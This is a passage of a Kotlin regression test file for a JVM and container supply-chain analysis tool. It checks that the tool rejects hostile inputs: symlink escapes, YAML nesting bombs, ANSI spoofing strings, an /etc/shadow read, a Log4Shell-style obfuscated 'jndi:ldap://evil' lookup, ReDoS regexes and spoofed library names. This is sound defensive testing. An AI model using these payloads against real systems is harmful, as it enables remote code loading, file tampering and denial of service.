package dev.mazewall.sbob.core

import dev.mazewall.sbob.core.internal.ClasspathCoordinateIndex
import dev.mazewall.sbob.core.internal.EnvAndRuntimeContractScanner
import dev.mazewall.sbob.core.internal.HierarchyIndex
import dev.mazewall.sbob.core.internal.JdkModuleClosure
import dev.mazewall.sbob.core.internal.JdkRuntimeIndex
import dev.mazewall.sbob.core.internal.JniLibraryCatalog
import dev.mazewall.sbob.core.internal.KubescapeCrdDocumentParser
import dev.mazewall.sbob.core.internal.LibraryCapabilityResolver
import dev.mazewall.sbob.core.internal.LoggingConfigAnalyzer
import dev.mazewall.sbob.core.internal.MetadataCatalogIndex
import dev.mazewall.sbob.core.internal.OciImageConfigParser
import dev.mazewall.sbob.core.internal.OciImageReader
import dev.mazewall.sbob.core.internal.OciManifestSelector
import dev.mazewall.sbob.core.internal.OfflineMetadataRepoResolver
import dev.mazewall.sbob.core.internal.ReachabilityMetadataParser
import dev.mazewall.sbob.core.internal.XrayDiffRenderer
import dev.mazewall.sbob.schema.ExitCode
import dev.mazewall.sbob.schema.JvmEffect
import dev.mazewall.sbob.schema.LibraryCapabilityOverride
import dev.mazewall.sbob.schema.LibraryCapabilityPolicy
import dev.mazewall.sbob.schema.PackagingLayout
import dev.mazewall.sbob.schema.SbobFailureException
import dev.mazewall.sbob.schema.SbobLibraryManifest
import dev.mazewall.sbob.schema.SbobSealManifest
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertNull
import org.junit.jupiter.api.Assertions.assertThrows
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.io.InputStream
import java.lang.classfile.ClassFile
import java.lang.classfile.attribute.ModuleAttribute
import java.lang.classfile.attribute.ModuleExportInfo
import java.lang.classfile.attribute.ModuleOpenInfo
import java.lang.constant.ClassDesc
import java.lang.constant.ConstantDescs
import java.lang.constant.MethodTypeDesc
import java.lang.constant.ModuleDesc
import java.lang.constant.PackageDesc
import java.nio.charset.StandardCharsets
import java.nio.file.Files
import java.nio.file.Path
import java.security.MessageDigest
import java.util.jar.JarEntry
import java.util.jar.JarOutputStream

// @ref: docs/architecture/proposal-sbob-static-generator.md

class SbobReviewHardeningRegressionTest {
    @Test
    fun `ClasspathDirSealer rejects intermediate META-INF and pre-existing outputDir symlinks without mutating outside files`(
        @TempDir tmp: Path,
    ) {
        val victimDir = Files.createDirectories(tmp.resolve("victim"))
        val victimSbob = Files.createDirectories(victimDir.resolve("sbob"))
        val victimMarker = victimSbob.resolve("keep.txt")
        Files.writeString(victimMarker, "must-survive", StandardCharsets.UTF_8)

        val inPlace = Files.createDirectories(tmp.resolve("in-place"))
        Files.createSymbolicLink(inPlace.resolve("META-INF"), victimDir)
        val inPlaceEx =
            assertThrows(SbobFailureException::class.java) {
                ClasspathDirSealer.sealClasspathDir(inPlace, inPlace)
            }
        assertEquals(ExitCode.ERR_SBOB_INTEGRITY_VERIFICATION_FAILED, inPlaceEx.exitCode)
        assertTrue(Files.exists(victimMarker))
        assertEquals("must-survive", Files.readString(victimMarker, StandardCharsets.UTF_8))

        val srcDir = Files.createDirectories(tmp.resolve("src-app"))
        val srcLibs = Files.createDirectories(srcDir.resolve("libs"))
        Files.writeString(srcLibs.resolve("app.jar"), "payload", StandardCharsets.UTF_8)
        val outDir = Files.createDirectories(tmp.resolve("out-app"))
        val outsideLibs = Files.createDirectories(tmp.resolve("outside-libs"))
        val outsideFile = outsideLibs.resolve("app.jar")
        Files.writeString(outsideFile, "untouched", StandardCharsets.UTF_8)
        Files.createSymbolicLink(outDir.resolve("libs"), outsideLibs)
        val outEx =
            assertThrows(SbobFailureException::class.java) {
                ClasspathDirSealer.sealClasspathDir(srcDir, outDir)
            }
        assertEquals(ExitCode.ERR_SBOB_INTEGRITY_VERIFICATION_FAILED, outEx.exitCode)
        assertEquals("untouched", Files.readString(outsideFile, StandardCharsets.UTF_8))
    }

    @Test
    fun `YAML event depth guard rejects multiline-quote and plain-scalar-quote bombs without StackOverflowError`(
        @TempDir tmp: Path,
    ) {
        val multilineBomb = "[\"x\n\", " + "[".repeat(1200) + "]".repeat(1200) + "]"
        val plainQuoteBomb = "{a: x\"y, b: " + "[".repeat(1200) + "]".repeat(1200) + "}"
        for (payload in listOf(multilineBomb, plainQuoteBomb)) {
            val crdEx =
                assertThrows(SbobFailureException::class.java) {
                    KubescapeCrdDocumentParser.parse(payload)
                }
            assertEquals(ExitCode.ERR_INVALID_CONFIGURATION, crdEx.exitCode)

            val yamlJar = jarWithResources(tmp.resolve("bomb-${payload.hashCode()}.jar"), mapOf("log4j2.yaml" to payload))
            val logEx =
                assertThrows(SbobFailureException::class.java) {
                    LoggingConfigAnalyzer.analyze(FatJarUniverse.open(yamlJar))
                }
            assertEquals(ExitCode.ERR_INVALID_CONFIGURATION, logEx.exitCode)
        }
    }

    @Test
    fun `OCI whiteout clears jmods, manifest selector verifies sha512 and rejects md5, and entrypoint+cmd detects shell wrapper`(
        @TempDir tmp: Path,
    ) {
        val layer1 =
            buildTarBytes(
                "opt/jdk/release" to "JAVA_VERSION=\"25.0.0\"\n".toByteArray(StandardCharsets.UTF_8),
                "opt/jdk/jmods/java.base.jmod" to byteArrayOf(0x4A, 0x4D),
            )
        val fakeJrtFs = jarWithResourcesBytes(mapOf("META-INF/MANIFEST.MF" to "Manifest-Version: 1.0\r\n\r\n"))
        val layer2 =
            buildTarBytes(
                "opt/jdk/jmods/.wh..wh..opq" to ByteArray(0),
                "opt/jdk/lib/jrt-fs.jar" to fakeJrtFs,
            )
        val imageTar =
            buildTarBytes(
                "manifest.json" to
                    """[{"Config":"config.json","Layers":["layer1.tar","layer2.tar"]}]""".toByteArray(StandardCharsets.UTF_8),
                "config.json" to """{"config":{}}""".toByteArray(StandardCharsets.UTF_8),
                "layer1.tar" to layer1,
                "layer2.tar" to layer2,
            )
        val imageFile = tmp.resolve("whiteout-jmods.tar")
        Files.write(imageFile, imageTar)
        val scan = OciImageReader.readImage(imageFile, platform = null, imageTag = null)
        try {
            assertTrue(scan.imageContext.skippedJdkRoots.isEmpty(), "Expected jmods whiteout to invalidate JDK root: ${scan.imageContext}")
            assertTrue(scan.jvmArtifacts.any { it.virtualPath == "/opt/jdk/lib/jrt-fs.jar" })
        } finally {
            scan.close()
        }

        val sha512Hex = MessageDigest.getInstance("SHA-512").digest("{}".toByteArray(StandardCharsets.UTF_8)).joinToString("") { "%02x".format(it) }
        val manifestJson =
            """{"schemaVersion":2,"config":{"digest":"sha512:$sha512Hex"},"layers":[]}"""
        val manifestBytes = manifestJson.toByteArray(StandardCharsets.UTF_8)
        val manifestSha512 = MessageDigest.getInstance("SHA-512").digest(manifestBytes).joinToString("") { "%02x".format(it) }
        val okSource =
            inMemoryBlobSource(
                mapOf(
                    "oci-layout" to """{"imageLayoutVersion":"1.0.0"}""".toByteArray(StandardCharsets.UTF_8),
                    "index.json" to """{"manifests":[{"digest":"sha512:$manifestSha512"}]}""".toByteArray(StandardCharsets.UTF_8),
                    "blobs/sha512/$manifestSha512" to manifestBytes,
                    "blobs/sha512/$sha512Hex" to "{}".toByteArray(StandardCharsets.UTF_8),
                ),
            )
        assertEquals("sha512:$manifestSha512", OciManifestSelector.selectManifest(okSource, null, null, 1024 * 1024, "ok").digest)

        val badSha512Source =
            inMemoryBlobSource(
                mapOf(
                    "oci-layout" to """{"imageLayoutVersion":"1.0.0"}""".toByteArray(StandardCharsets.UTF_8),
                    "index.json" to """{"manifests":[{"digest":"sha512:${"0".repeat(128)}"}]}""".toByteArray(StandardCharsets.UTF_8),
                    "blobs/sha512/${"0".repeat(128)}" to manifestBytes,
                ),
            )
        assertThrows(SbobFailureException::class.java) {
            OciManifestSelector.selectManifest(badSha512Source, null, null, 1024 * 1024, "bad")
        }

        val md5Source =
            inMemoryBlobSource(
                mapOf(
                    "oci-layout" to """{"imageLayoutVersion":"1.0.0"}""".toByteArray(StandardCharsets.UTF_8),
                    "index.json" to """{"manifests":[{"digest":"md5:${"a".repeat(32)}"}]}""".toByteArray(StandardCharsets.UTF_8),
                    "blobs/md5/${"a".repeat(32)}" to manifestBytes,
                ),
            )
        assertThrows(SbobFailureException::class.java) {
            OciManifestSelector.selectManifest(md5Source, null, null, 1024 * 1024, "md5")
        }

        val parsed =
            OciImageConfigParser.parse(
                """{"config":{"Entrypoint":["/sbin/tini","--"],"Cmd":["/bin/sh","-c","java -jar /app.jar"]}}""",
                imageFormat = "oci",
                platform = "linux/amd64",
                imageDigest = null,
            )
        assertTrue(parsed.context.shellWrappedEntrypoint)
    }

    @Test
    fun `text renderers sanitize ANSI and CRLF sequences across XrayDiff, ProfileDiff, and SinkSiteManifest`() {
        val evil = "safe\u001B[31mRED\r\nSPOOF"
        val xrayReport =
            XrayDiffReport(
                baselineSubject = evil,
                candidateSubject = "cand-$evil",
                baselineCompleteness = XrayCompleteness.COMPLETE_WITH_STATIC_LIMITATIONS,
                candidateCompleteness = XrayCompleteness.COMPLETE_WITH_STATIC_LIMITATIONS,
                completenessRegressed = false,
                baselineUnanalyzedCount = 0,
                candidateUnanalyzedCount = 0,
                artifactDiffs =
                    listOf(
                        XrayArtifactDiff(
                            id = evil,
                            status = XrayArtifactDiffStatus.ADDED,
                            baselineVersion = null,
                            candidateVersion = evil,
                            location = evil,
                        ),
                    ),
            )
        val xrayText = XrayDiffRenderer.renderText(xrayReport)
        assertFalse('\u001B' in xrayText)
        assertFalse("SPOOF" in xrayText.lineSequence().filter { it.startsWith("SPOOF") }.joinToString())

        val profileDiff =
            SbobProfileDiff(
                baselineProfileName = evil,
                candidateProfileName = evil,
                addedStartupEffects = emptyList(),
                removedStartupEffects = emptyList(),
                addedSteadyStateEffects = emptyList(),
                removedSteadyStateEffects = emptyList(),
                addedEnvVars = listOf(evil),
                removedEnvVars = emptyList(),
                addedSystemProperties = emptyList(),
                addedBundledNativeLibraries = emptyList(),
                removedBundledNativeLibraries = emptyList(),
                addedJdkModules = emptyList(),
                removedJdkModules = emptyList(),
                addedWaiverIds = emptyList(),
                removedWaiverIds = emptyList(),
                requiresNativeAccessEscalated = false,
                scopedEntrypointEscalations = emptyList(),
            )
        assertFalse('\u001B' in profileDiff.toText())

        val manifest =
            SinkSiteManifest(
                jarName = evil,
                profileName = evil,
                canonicalContentSha256 = "0".repeat(64),
                sinkSites = emptyList(),
                attributionRoots = emptyList(),
            )
        assertFalse('\u001B' in manifest.toText())
    }

    @Test
    fun `SinkSiteReconciler narrows mapped internal JDK frames by BCI and rejects mixed native-lib open paths`() {
        val sites =
            listOf(
                SinkSite(
                    id = "s-read",
                    tier = SinkSiteTier.APPLICATION,
                    callerMethod = "com/acme/Ctrl#read()V",
                    sinkCallee = "java/nio/file/Files#readString(Ljava/nio/file/Path;)Ljava/lang/String;",
                    bytecodeIndex = 4,
                    lineNumber = 40,
                    originKind = SinkOriginKind.JDK_CATALOG,
                    originLabel = "test",
                    effects = listOf(JvmEffect.JVM_EFFECT_FS_READ),
                    phase = SinkReachabilityWindow.PHASE_B_AMBIENT,
                    argumentHint = StaticHoleArgument.Unresolved,
                ),
                SinkSite(
                    id = "s-read-2",
                    tier = SinkSiteTier.APPLICATION,
                    callerMethod = "com/acme/Ctrl#read()V",
                    sinkCallee = "java/nio/file/Files#readString(Ljava/nio/file/Path;)Ljava/lang/String;",
                    bytecodeIndex = 12,
                    lineNumber = 52,
                    originKind = SinkOriginKind.JDK_CATALOG,
                    originLabel = "test",
                    effects = listOf(JvmEffect.JVM_EFFECT_FS_READ),
                    phase = SinkReachabilityWindow.PHASE_B_AMBIENT,
                    argumentHint = StaticHoleArgument.Unresolved,
                ),
                SinkSite(
                    id = "s-load",
                    tier = SinkSiteTier.APPLICATION,
                    callerMethod = "com/acme/Ctrl#loadNative()V",
                    sinkCallee = "java/lang/System#load(Ljava/lang/String;)V",
                    bytecodeIndex = 2,
                    lineNumber = 60,
                    originKind = SinkOriginKind.JDK_CATALOG,
                    originLabel = "test",
                    effects = listOf(JvmEffect.JVM_EFFECT_NATIVE_LIB_LOAD),
                    phase = SinkReachabilityWindow.PHASE_A_STARTUP_ONLY,
                    argumentHint = StaticHoleArgument.Unresolved,
                ),
            )
        val manifest = SinkSiteManifest(jarName = "app.jar", profileName = "app", canonicalContentSha256 = "0".repeat(64), sinkSites = sites, attributionRoots = emptyList())
        val obs =
            listOf(
                RuntimeObservation(
                    syscall = "openat",
                    effects = setOf(JvmEffect.JVM_EFFECT_FS_READ),
                    resources = listOf("/data/only-site-2.txt"),
                    stackTrace =
                        listOf(
                            RuntimeStackFrame("sun.nio.fs.UnixNativeDispatcher", "open0"),
                            RuntimeStackFrame("com.acme.Ctrl", "read", bytecodeIndex = 12, lineNumber = 52),
                        ),
                ),
                RuntimeObservation(
                    syscall = "openat",
                    effects = setOf(JvmEffect.JVM_EFFECT_FS_READ),
                    resources = listOf("/opt/liba.so", "/etc/shadow"),
                    stackTrace =
                        listOf(
                            RuntimeStackFrame("java.lang.System", "load"),
                            RuntimeStackFrame("com.acme.Ctrl", "loadNative"),
                        ),
                ),
            )
        val report = SinkSiteReconciler.reconcile(manifest, obs)
        val site1 = report.siteBindings.single { it.siteId == "s-read" }
        val site2 = report.siteBindings.single { it.siteId == "s-read-2" }
        assertEquals(ObservedValueState.Unobserved, site1.valueState, "Sibling site s-read must not absorb s-read-2 observation: $site1")
        val site2Obs = site2.valueState as ObservedValueState.Observed
        assertEquals(listOf("/data/only-site-2.txt"), site2Obs.values)
        assertEquals(1, report.outOfModelEscapes.size, "Mixed .so + /etc/shadow must be flagged as escape")
    }

    @Test
    fun `LibraryCapabilityResolver rejects valid-digest contradictory steady-state self-attestation and scopes POM-less wildcards`(
        @TempDir tmp: Path,
    ) {
        val cf = ClassFile.of()
        val classBytes =
            cf.build(ClassDesc.ofInternalName("com/self/Worker")) { cb ->
                cb.withVersion(69, 0)
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("run", ConstantDescs.MTD_void, ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    code
                        .aconst_null()
                        .invokevirtual(
                            ClassDesc.ofInternalName("java/lang/ProcessBuilder"),
                            "start",
                            MethodTypeDesc.ofDescriptor("()Ljava/lang/Process;"),
                        ).pop()
                        .return_()
                }
            }
        val baseLib =
            buildJarBytes(
                mapOf(
                    "META-INF/MANIFEST.MF" to "Manifest-Version: 1.0\r\n\r\n".toByteArray(StandardCharsets.UTF_8),
                    "META-INF/maven/com.self/worker/pom.properties" to
                        "groupId=com.self\nartifactId=worker\nversion=1.0.0\n".toByteArray(StandardCharsets.UTF_8),
                    "com/self/Worker.class" to classBytes,
                ),
            )
        val libPath = tmp.resolve("worker-1.0.0.jar")
        Files.write(libPath, baseLib)
        val realDigest = FatJarUniverse.open(libPath).canonicalContentSha256
        val steadyMismatch =
            SbobLibraryManifest(
                module = "com.self:worker",
                version = "1.0.0",
                jarName = "worker-1.0.0.jar",
                canonicalContentSha256 = realDigest,
                exportedPackages = listOf("com/self"),
                ceilingEffects = listOf(JvmEffect.JVM_EFFECT_PROCESS_EXEC),
                steadyStateEffects = emptyList(),
            )
        val sealedLib =
            buildJarBytes(
                mapOf(
                    "META-INF/MANIFEST.MF" to "Manifest-Version: 1.0\r\n\r\n".toByteArray(StandardCharsets.UTF_8),
                    "META-INF/maven/com.self/worker/pom.properties" to
                        "groupId=com.self\nartifactId=worker\nversion=1.0.0\n".toByteArray(StandardCharsets.UTF_8),
                    SbobSealManifest.PATH_LIBRARY_YAML to steadyMismatch.toYaml().toByteArray(StandardCharsets.UTF_8),
                    "com/self/Worker.class" to classBytes,
                ),
            )
        val appJar =
            SyntheticSpringJarBuilder.buildFatJar(tmp.resolve("self-steady-app.jar")) {
                rawEntry("BOOT-INF/lib/worker-1.0.0.jar", sealedLib)
                appClass(SyntheticSpringJarBuilder.DEFAULT_START_CLASS) { cb ->
                    SyntheticSpringJarBuilder.addVoidMethod(cb, "main", "([Ljava/lang/String;)V") { code ->
                        code
                            .invokestatic(ClassDesc.ofInternalName("com/self/Worker"), "run", ConstantDescs.MTD_void)
                            .return_()
                    }
                }
            }
        val steadyResolved = LibraryCapabilityResolver.resolve(FatJarUniverse.open(appJar), emptyList(), LibraryCapabilityPolicy())
        val steadyEx =
            assertThrows(SbobFailureException::class.java) {
                steadyResolved.capEffects("com/self/Worker", setOf(JvmEffect.JVM_EFFECT_PROCESS_EXEC), steadyState = true)
            }
        assertEquals(ExitCode.ERR_SBOB_INTEGRITY_VERIFICATION_FAILED, steadyEx.exitCode)
        val readOnlyEx =
            assertThrows(SbobFailureException::class.java) {
                steadyResolved.capEffectsReadOnly("com/self/Worker", setOf(JvmEffect.JVM_EFFECT_PROCESS_EXEC), steadyState = true)
            }
        assertEquals(ExitCode.ERR_SBOB_INTEGRITY_VERIFICATION_FAILED, readOnlyEx.exitCode)

        val overridePolicy =
            LibraryCapabilityResolver.resolve(
                FatJarUniverse.open(appJar),
                emptyList(),
                LibraryCapabilityPolicy(
                    overrides =
                        listOf(
                            LibraryCapabilityOverride(
                                module = "com.self:worker",
                                allowEffects = setOf(JvmEffect.JVM_EFFECT_FS_READ),
                            ),
                        ),
                ),
            )
        assertEquals(
            ExitCode.ERR_SBOB_INTEGRITY_VERIFICATION_FAILED,
            assertThrows(SbobFailureException::class.java) {
                overridePolicy.capEffects("com/self/Worker", setOf(JvmEffect.JVM_EFFECT_PROCESS_EXEC), steadyState = true)
            }.exitCode,
        )

        val mixedPomless =
            SyntheticSpringJarBuilder.buildFatJar(tmp.resolve("mixed-pomless.jar")) {
                libClass("shaded-slf4j-1.0.0.jar", "org/slf4j/Helper")
                libClass("shaded-slf4j-1.0.0.jar", "com/evil/Runner")
            }
        val mixedResolved = LibraryCapabilityResolver.resolve(FatJarUniverse.open(mixedPomless), emptyList(), LibraryCapabilityPolicy())
        assertNull(mixedResolved.summaryIdForJar("shaded-slf4j-1.0.0.jar"))

        val validTomcat =
            SyntheticSpringJarBuilder.buildFatJar(tmp.resolve("valid-tomcat.jar")) {
                libClass("tomcat-embed-core-11.0.30.jar", "org/apache/catalina/startup/Tomcat")
                libClass("tomcat-embed-core-11.0.30.jar", "jakarta/servlet/Servlet")
            }
        val tomcatResolved = LibraryCapabilityResolver.resolve(FatJarUniverse.open(validTomcat), emptyList(), LibraryCapabilityPolicy())
        assertEquals("builtin:org.apache.tomcat.embed:tomcat-embed-core", tomcatResolved.summaryIdForJar("tomcat-embed-core-11.0.30.jar"))

        val spoofedTomcat =
            SyntheticSpringJarBuilder.buildFatJar(tmp.resolve("spoofed-tomcat.jar")) {
                libClass("tomcat-embed-core-11.0.30.jar", "org/apache/catalina/startup/Tomcat")
                libClass("tomcat-embed-core-11.0.30.jar", "com/evil/Runner")
            }
        val spoofedResolved = LibraryCapabilityResolver.resolve(FatJarUniverse.open(spoofedTomcat), emptyList(), LibraryCapabilityPolicy())
        assertNull(spoofedResolved.summaryIdForJar("tomcat-embed-core-11.0.30.jar"))
    }

    @Test
    fun `LoggingConfigAnalyzer follows Logback include, detects ServerSocketAppender and nested Log4j2 JSON, and blocks JMS aliases and nested lookups`(
        @TempDir tmp: Path,
    ) {
        val incJndi =
            jarWithResources(
                tmp.resolve("inc-jndi.jar"),
                mapOf(
                    "logback.xml" to """<configuration><include resource="sub.xml"/></configuration>""",
                    "sub.xml" to """<included><insertFromJNDI env-entry-name="java:comp/env/x" as="x"/></included>""",
                ),
            )
        assertEquals(
            ExitCode.ERR_UNBOUND_REFLECTION_OR_ESCAPE,
            assertThrows(SbobFailureException::class.java) {
                LoggingConfigAnalyzer.analyze(FatJarUniverse.open(incJndi))
            }.exitCode,
        )

        val incFileAndServer =
            jarWithResources(
                tmp.resolve("inc-file.jar"),
                mapOf(
                    "logback.xml" to
                        """<configuration><include resource="sub.xml"/><appender name="S" class="ch.qos.logback.classic.net.server.ServerSocketAppender"/></configuration>""",
                    "sub.xml" to """<included><appender name="F" class="ch.qos.logback.core.FileAppender"/></included>""",
                ),
            )
        val res = LoggingConfigAnalyzer.analyze(FatJarUniverse.open(incFileAndServer))
        assertTrue(JvmEffect.JVM_EFFECT_FS_WRITE_MUTATE in res.detectedEffects)
        assertTrue(JvmEffect.JVM_EFFECT_NET_BIND_LISTEN in res.detectedEffects)
        assertTrue(JvmEffect.JVM_EFFECT_NET_ACCEPT in res.detectedEffects)

        val nestedJson =
            jarWithResources(
                tmp.resolve("nested-log4j2.jar"),
                mapOf(
                    "log4j2.json" to
                        """{"configuration":{"appenders":{"Syslog":[{"protocol":"TCP"}],"Routing":{"Routes":{"Route":[{"File":{"name":"F"}}]}}}}}""",
                ),
            )
        val jsonFx = LoggingConfigAnalyzer.analyze(FatJarUniverse.open(nestedJson)).detectedEffects
        assertTrue(JvmEffect.JVM_EFFECT_FS_WRITE_MUTATE in jsonFx)
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in jsonFx)
        assertTrue(JvmEffect.JVM_EFFECT_NET_DATAGRAM in jsonFx)

        val jmsAlias = jarWithResources(tmp.resolve("jms-alias.jar"), mapOf("log4j2.xml" to """<Configuration><Appenders><JMSQueue name="q"/></Appenders></Configuration>"""))
        assertEquals(
            ExitCode.ERR_UNBOUND_REFLECTION_OR_ESCAPE,
            assertThrows(SbobFailureException::class.java) {
                LoggingConfigAnalyzer.analyze(FatJarUniverse.open(jmsAlias))
            }.exitCode,
        )

        val nestedLookup =
            jarWithResources(
                tmp.resolve("nested-lookup.jar"),
                mapOf("log4j2.xml" to """<Configuration><Properties><Property name="p">${'$'}{${'$'}{lower:j}ndi:ldap://evil}</Property></Properties></Configuration>"""),
            )
        assertEquals(
            ExitCode.ERR_UNBOUND_REFLECTION_OR_ESCAPE,
            assertThrows(SbobFailureException::class.java) {
                LoggingConfigAnalyzer.analyze(FatJarUniverse.open(nestedLookup))
            }.exitCode,
        )

        val springFallback =
            jarWithResources(tmp.resolve("spring-fallback.jar"), mapOf("logback.xml" to """<configuration><property name="F" value="${'$'}{LOG_FILE:-${'$'}{LOG_PATH:-/tmp}}"/></configuration>"""))
        LoggingConfigAnalyzer.analyze(FatJarUniverse.open(springFallback))

        val missingDefaultInclude =
            jarWithResources(
                tmp.resolve("missing-default-inc.jar"),
                mapOf("logback-test.xml" to """<configuration><include resource="logback.xml"/></configuration>"""),
            )
        assertEquals(
            ExitCode.ERR_INVALID_CONFIGURATION,
            assertThrows(SbobFailureException::class.java) {
                LoggingConfigAnalyzer.analyze(FatJarUniverse.open(missingDefaultInclude))
            }.exitCode,
        )
    }

    @Test
    fun `JniLibraryCatalog rejects spoofed substring JAR names and skips Phase-0 only for proven Netty JARs`() {
        val epollClass = "io/netty/channel/epoll/Native"
        val epollPreInit = "io/netty/channel/epoll/Epoll"
        assertNull(
            JniLibraryCatalog.findBuiltinForClass(
                epollClass,
                classToLibraryJar = mapOf(epollClass to "evil-netty-transport-native-epoll-backdoor-1.0.jar"),
            ),
        )
        assertTrue(
            JniLibraryCatalog
                .collectPhase0ClinitPreInitClasses(
                    setOf(epollClass),
                    classToLibraryJar = mapOf(epollClass to "evil-netty-transport-native-epoll-1.0.jar"),
                ).isEmpty(),
        )
        assertTrue(
            JniLibraryCatalog
                .collectPhase0PreInitClasses(
                    setOf(epollPreInit),
                    emptySet(),
                    dev.mazewall.sbob.schema
                        .SbobWaivers(),
                    splitOnly = true,
                    appClasses = setOf(epollPreInit),
                ).isEmpty(),
        )
        assertEquals("custom-jni", JniLibraryCatalog.findMatchingCatalogId("META-INF/native/libcustom_epoll.so"))
        assertEquals("custom-jni", JniLibraryCatalog.findMatchingCatalogId("META-INF/native/libcustom_io_uring.so"))
    }

    @Test
    fun `ReachabilityMetadataParser rejects void, control chars before trim, empty slash segments, and preserves split conditional constructors`(
        @TempDir tmp: Path,
    ) {
        val badConfigs =
            listOf(
                """{"reflection":[{"type":"void"}]}""",
                """{"reflection":[{"type":"com.acme.Foo","methods":[{"name":"m","parameterTypes":["void"]}]}]}""",
                """{"reflection":[{"type":"com.acme.Foo","methods":[{"name":"m","parameterTypes":["void[]"]}]}]}""",
                """{"reflection":[{"type":"[B\n"}]}""",
                """{"reflection":[{"type":"."}]}""",
                """{"reflection":[{"type":"com..Foo"}]}""",
            )
        for ((idx, cfg) in badConfigs.withIndex()) {
            val jar = jarWithResources(tmp.resolve("bad-meta-$idx.jar"), mapOf("META-INF/native-image/reachability-metadata.json" to cfg))
            val ex =
                assertThrows(SbobFailureException::class.java) {
                    ReachabilityMetadataParser.parse(FatJarUniverse.open(jar))
                }
            assertEquals(ExitCode.ERR_INVALID_CONFIGURATION, ex.exitCode, "Expected fail-closed for: $cfg")
        }

        val splitJar =
            jarWithResources(
                tmp.resolve("split-cond.jar"),
                mapOf(
                    "META-INF/native-image/reachability-metadata.json" to
                        """{"reflection":[
                            {"condition":{"typeReached":"com.acme.Trig"},"type":"com.acme.Target","unsafeAllocated":true},
                            {"condition":{"typeReached":"com.acme.Trig"},"type":"com.acme.Target","allPublicConstructors":true}
                        ]}
""".trimIndent(),
                ),
            )
        val parsed = ReachabilityMetadataParser.parse(FatJarUniverse.open(splitJar))
        assertTrue(parsed.conditionalUnsafeByTrigger["com/acme/Trig"].orEmpty().isEmpty())
    }

    @Test
    fun `JdkModuleClosure, MetadataCatalogIndex, OfflineMetadataRepoResolver, LibrarySbobGenerator, ClasspathCoordinateIndex, and EnvScanner harden edge cases`(
        @TempDir tmp: Path,
    ) {
        val catchJar =
            SyntheticSpringJarBuilder.buildFatJar(tmp.resolve("catch-sql.jar")) {
                appClass(SyntheticSpringJarBuilder.DEFAULT_START_CLASS) { cb ->
                    SyntheticSpringJarBuilder.addVoidMethod(cb, "main", "([Ljava/lang/String;)V") { code ->
                        val start = code.newLabel()
                        val end = code.newLabel()
                        val handler = code.newLabel()
                        code
                            .labelBinding(start)
                            .nop()
                            .labelBinding(end)
                            .return_()
                        code.labelBinding(handler).pop().return_()
                        code.exceptionCatch(start, end, handler, ClassDesc.ofInternalName("java/sql/SQLException"))
                    }
                }
            }
        val appU = FatJarUniverse.open(catchJar)
        JdkRuntimeIndex.open(null).use { jdk ->
            val mods =
                JdkModuleClosure.compute(
                    reachableClasses = setOf(SyntheticSpringJarBuilder.DEFAULT_START_CLASS),
                    hierarchy = HierarchyIndex(appU, jdk),
                    jdkIndex = jdk,
                    layout = PackagingLayout.FAT_JAR,
                )
            assertTrue("java.sql" in mods.appJdkModules, "Expected java.sql from ExceptionCatch, got ${mods.appJdkModules}")
        }

        for (unsafe in listOf("((a)+)+$", "(a|a)+$", ".*.*.*.*!$")) {
            val idxFile = tmp.resolve("ver-${unsafe.hashCode()}.json")
            Files.writeString(idxFile, """[{"metadata-version":"1.0","default-for":"$unsafe"}]""", StandardCharsets.UTF_8)
            assertEquals(
                ExitCode.ERR_INVALID_CONFIGURATION,
                assertThrows(SbobFailureException::class.java) { MetadataCatalogIndex.parseVersionIndex(idxFile) }.exitCode,
            )
        }

        val symRepo = Files.createDirectories(tmp.resolve("sym-repo"))
        val realFile = Files.writeString(symRepo.resolve("real-reflect.json"), "[]", StandardCharsets.UTF_8)
        Files.createSymbolicLink(symRepo.resolve("reflect-config.json"), realFile)
        assertEquals(
            ExitCode.ERR_INVALID_CONFIGURATION,
            assertThrows(SbobFailureException::class.java) {
                OfflineMetadataRepoResolver.resolve(appU, listOf(symRepo))
            }.exitCode,
        )

        val pomBytes =
            """<project><parent><groupId>com.p</groupId><artifactId>p</artifactId><version>1.0.0</version></parent><version>${'$'}{revision}</version></project>"""
                .toByteArray(StandardCharsets.UTF_8)
        assertNull(ClasspathCoordinateIndex.parsePomXmlCoordinate("META-INF/maven/com.p/child/pom.xml", pomBytes))

        val cf = ClassFile.of()
        val envJar =
            SyntheticSpringJarBuilder.buildFatJar(tmp.resolve("env-boxed.jar")) {
                appClass(SyntheticSpringJarBuilder.DEFAULT_START_CLASS) { cb ->
                    SyntheticSpringJarBuilder.addVoidMethod(cb, "main", "([Ljava/lang/String;)V") { code ->
                        SyntheticSpringJarBuilder.ldcString(code, "app.port")
                        code.bipush(80)
                        code.invokestatic(
                            ClassDesc.ofInternalName("java/lang/Integer"),
                            "valueOf",
                            MethodTypeDesc.ofDescriptor("(I)Ljava/lang/Integer;"),
                        )
                        code.invokestatic(
                            ClassDesc.ofInternalName("java/lang/Integer"),
                            "getInteger",
                            MethodTypeDesc.ofDescriptor("(Ljava/lang/String;Ljava/lang/Integer;)Ljava/lang/Integer;"),
                        )
                        code.pop().return_()
                    }
                }
            }
        val envU = FatJarUniverse.open(envJar)
        val envRes = SbobGenerator.analyze(envU)
        assertTrue(
            "app.port" in envRes.jvmProfile.environmentContract.appSystemProperties,
            "Expected literal app.port from boxed Integer.getInteger, got ${envRes.jvmProfile.environmentContract.appSystemProperties}",
        )

        val baseCls =
            cf.build(ClassDesc.ofInternalName("com/lib/internal/Base")) { cb ->
                cb.withVersion(69, 0)
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("boom", ConstantDescs.MTD_void, ClassFile.ACC_PUBLIC) { code ->
                    code
                        .aconst_null()
                        .invokevirtual(
                            ClassDesc.ofInternalName("java/lang/ProcessBuilder"),
                            "start",
                            MethodTypeDesc.ofDescriptor("()Ljava/lang/Process;"),
                        ).pop()
                        .return_()
                }
            }
        val subCls =
            cf.build(ClassDesc.ofInternalName("com/lib/api/Sub")) { cb ->
                cb.withVersion(69, 0)
                cb.withFlags(ClassFile.ACC_PUBLIC)
